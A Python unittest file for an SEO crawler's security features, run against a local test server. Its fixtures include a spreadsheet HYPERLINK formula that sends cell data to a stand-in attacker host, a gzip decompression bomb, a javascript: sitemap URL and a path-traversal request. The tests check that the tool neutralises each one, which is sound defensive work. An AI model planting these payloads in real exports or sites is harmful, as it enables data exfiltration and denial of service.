"""Security regression tests (findings from the code review) and tests for the website security checks."""
import gzip
import http.client
import json
import os
import sys
import tempfile
import threading
import time
import unittest
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))

from seo.analyzer import analyze
from seo.db import DB
from seo.http import MAX_BODY_BYTES, Fetcher
from seo.service import Service

PAGES = {
    "/": ('<html lang="en"><head><meta charset="utf-8"><title>=HYPERLINK("http://attacker.example/?d="&A1,"x") home</title></head><body><h1>Home</h1>'
          '<p>' + "word " * 60 + '</p><a href="/login">Login</a> <a href="/files/">Files</a></body></html>'),
    "/login": ('<html lang="en"><head><meta charset="utf-8"><title>Customer login page for the shop</title></head><body><h1>Login</h1>'
               '<form action="/auth" method="post"><label for="p">Password</label><input id="p" type="password"></form></body></html>'),
    "/files/": '<html><head><title>Index of /files</title></head><body><h1>Index of /files</h1><a href="/">Parent</a></body></html>',
    "/.git/HEAD": "ref: refs/heads/main\n",
    "/robots.txt": "User-agent: *\nDisallow:\nSitemap: javascript:alert(1)\n",
}
BOMB = gzip.compress(b"<html><body>" + b"A" * (40 * 1024 * 1024), 9)


class H(BaseHTTPRequestHandler):
    def log_message(self, *a):
        pass

    def do_GET(self):
        if self.path == "/bomb":
            d = BOMB
            self.send_response(200)
            self.send_header("Content-Type", "text/html")
            self.send_header("Content-Encoding", "gzip")
        elif self.path in PAGES:
            d = PAGES[self.path].encode()
            self.send_response(200)
            self.send_header("Content-Type", "text/plain" if self.path in ("/robots.txt", "/.git/HEAD") else "text/html")
            self.send_header("Server", "Apache/2.4.29 (Ubuntu)")
            self.send_header("Set-Cookie", "session=SECRETVALUE123; Path=/")
        else:
            d = b"not found"
            self.send_response(404)
        self.send_header("Content-Length", str(len(d)))
        self.end_headers()
        self.wfile.write(d)


class TestSecurity(unittest.TestCase):
    @classmethod
    def setUpClass(cls):
        cls.srv = ThreadingHTTPServer(("127.0.0.1", 0), H)
        threading.Thread(target=cls.srv.serve_forever, daemon=True).start()
        cls.base = f"http://127.0.0.1:{cls.srv.server_address[1]}"

    @classmethod
    def tearDownClass(cls):
        cls.srv.shutdown()

    def audit(self, owned, probes):
        svc = Service(DB(os.path.join(tempfile.mkdtemp(), "s.db")))
        svc.db.set_setting("allow_private_networks", True)
        p = svc.create_project({"url": self.base, "ownership_confirmed": owned, "crawl_config": {"security_probes": probes, "timeout": 5}})
        cid = svc.start_crawl(p["id"])
        while cid in svc.running:
            time.sleep(0.2)
        issues = svc.list_issues(p["id"], {"status": "all", "limit": 500})["issues"]
        return svc, cid, {(i["code"], i["url"].replace(self.base, "")): i for i in issues}

    # ---------------- regressions for the confirmed review findings
    def test_decompression_is_bounded(self):
        r = Fetcher(allow_private=True, timeout=20).fetch(self.base + "/bomb", read="html")
        self.assertLessEqual(len(r["body"]), MAX_BODY_BYTES)
        self.assertTrue(r["truncated"])

    def test_csv_export_neutralises_formulas(self):
        svc, cid, _ = self.audit(False, False)
        rows = [l for l in svc.export_csv(cid, "pages").splitlines() if "HYPERLINK" in l]
        self.assertTrue(rows)
        self.assertIn(",\"'=HYPERLINK", rows[0])

    def test_non_http_sitemap_urls_are_ignored(self):
        svc, cid, found = self.audit(False, False)
        files = svc.crawl(cid)["meta"]["sitemap_files"]
        self.assertFalse(any(f["url"].startswith("javascript:") for f in files))
        self.assertFalse(any(u.startswith("javascript:") for _, u in found))

    def test_static_files_cannot_escape_static_dir(self):
        from seo.server import serve
        svc = Service(DB(os.path.join(tempfile.mkdtemp(), "a.db")))
        app = serve(svc, 0)
        threading.Thread(target=app.serve_forever, daemon=True).start()
        try:
            c = http.client.HTTPConnection("127.0.0.1", app.server_address[1], timeout=5)
            c.request("GET", "/../seo/server.py")
            body = c.getresponse().read()
            self.assertNotIn(b"def make_handler", body)
            self.assertIn(b"SiteCrawler", body)  # falls back to the app page
        finally:
            app.shutdown()

    # ---------------- website security checks
    def test_security_checks(self):
        svc, cid, found = self.audit(owned=False, probes=True)
        for code, path in [("security_headers_missing", "/"), ("server_version_disclosed", "/"), ("cookie_flags_missing", "/"),
                           ("password_over_http", "/login"), ("directory_listing", "/files/"), ("https_missing", "/")]:
            self.assertIn((code, path), found, code)
        ck = found[("cookie_flags_missing", "/")]
        self.assertNotIn("SECRETVALUE123", json.dumps(ck))  # cookie values are never stored
        self.assertEqual(ck["severity"], "notice")          # http site: Secure flag isn't expected
        self.assertNotIn(("exposed_sensitive_file", "/"), found)  # probes need confirmed ownership
        self.assertIn("security", svc.crawl(cid)["scores"])

    def test_exposed_files_only_for_owned_sites(self):
        _, _, found = self.audit(owned=True, probes=True)
        ex = [i for (c, _), i in found.items() if c == "exposed_sensitive_file"]
        self.assertEqual(len(ex), 1)
        self.assertEqual(ex[0]["evidence"]["path"], "/.git/HEAD")
        self.assertNotIn("refs/heads/main", json.dumps(ex[0]))  # contents are not stored
        _, _, found2 = self.audit(owned=True, probes=False)
        self.assertFalse([1 for (c, _) in found2 if c == "exposed_sensitive_file"])

    def test_tls_and_https_site_checks(self):
        page = {"url": "https://e.com/", "kind": "page", "status": 200, "content_type": "text/html", "titles": ["Title long enough to pass"],
                "title": "Title long enough to pass", "meta_descriptions": [], "headings": [], "images": [], "canonicals": ["https://e.com/"],
                "word_count": 300, "meta_robots": [], "depth": 0, "final_url": "",
                "headers": {"set-cookie": ["sid; Path=/; HttpOnly; SameSite=Lax"], "content-security-policy": "default-src 'self'; frame-ancestors 'self'",
                            "x-content-type-options": "nosniff", "referrer-policy": "no-referrer"},
                "form_actions": ["http://e.com/subscribe"], "has_password": True}
        ctx = {"start_url": "https://e.com/", "pages": [page], "links": [], "sitemap_urls": {}, "sitemap_files": [{"url": "x", "status": 200}],
               "robots_found": True, "site_checks": {"tls": {"valid": True, "expires": "2026-12-01", "days_left": 7, "issuer": "Let's Encrypt"}}}
        codes = {i["code"]: i for i in analyze(ctx)["issues"]}
        self.assertIn("tls_certificate_expiring", codes)
        self.assertIn("hsts_missing", codes)
        self.assertNotIn("security_headers_missing", codes)
        self.assertEqual(codes["cookie_flags_missing"]["severity"], "warning")  # https site, cookie lacks Secure
        self.assertEqual(codes["insecure_form"]["severity"], "critical")       # password form posting to http
        ctx["site_checks"] = {"tls": {"valid": False, "error": "certificate has expired"}}
        self.assertIn("tls_certificate_invalid", {i["code"] for i in analyze(ctx)["issues"]})


if __name__ == "__main__":
    unittest.main()
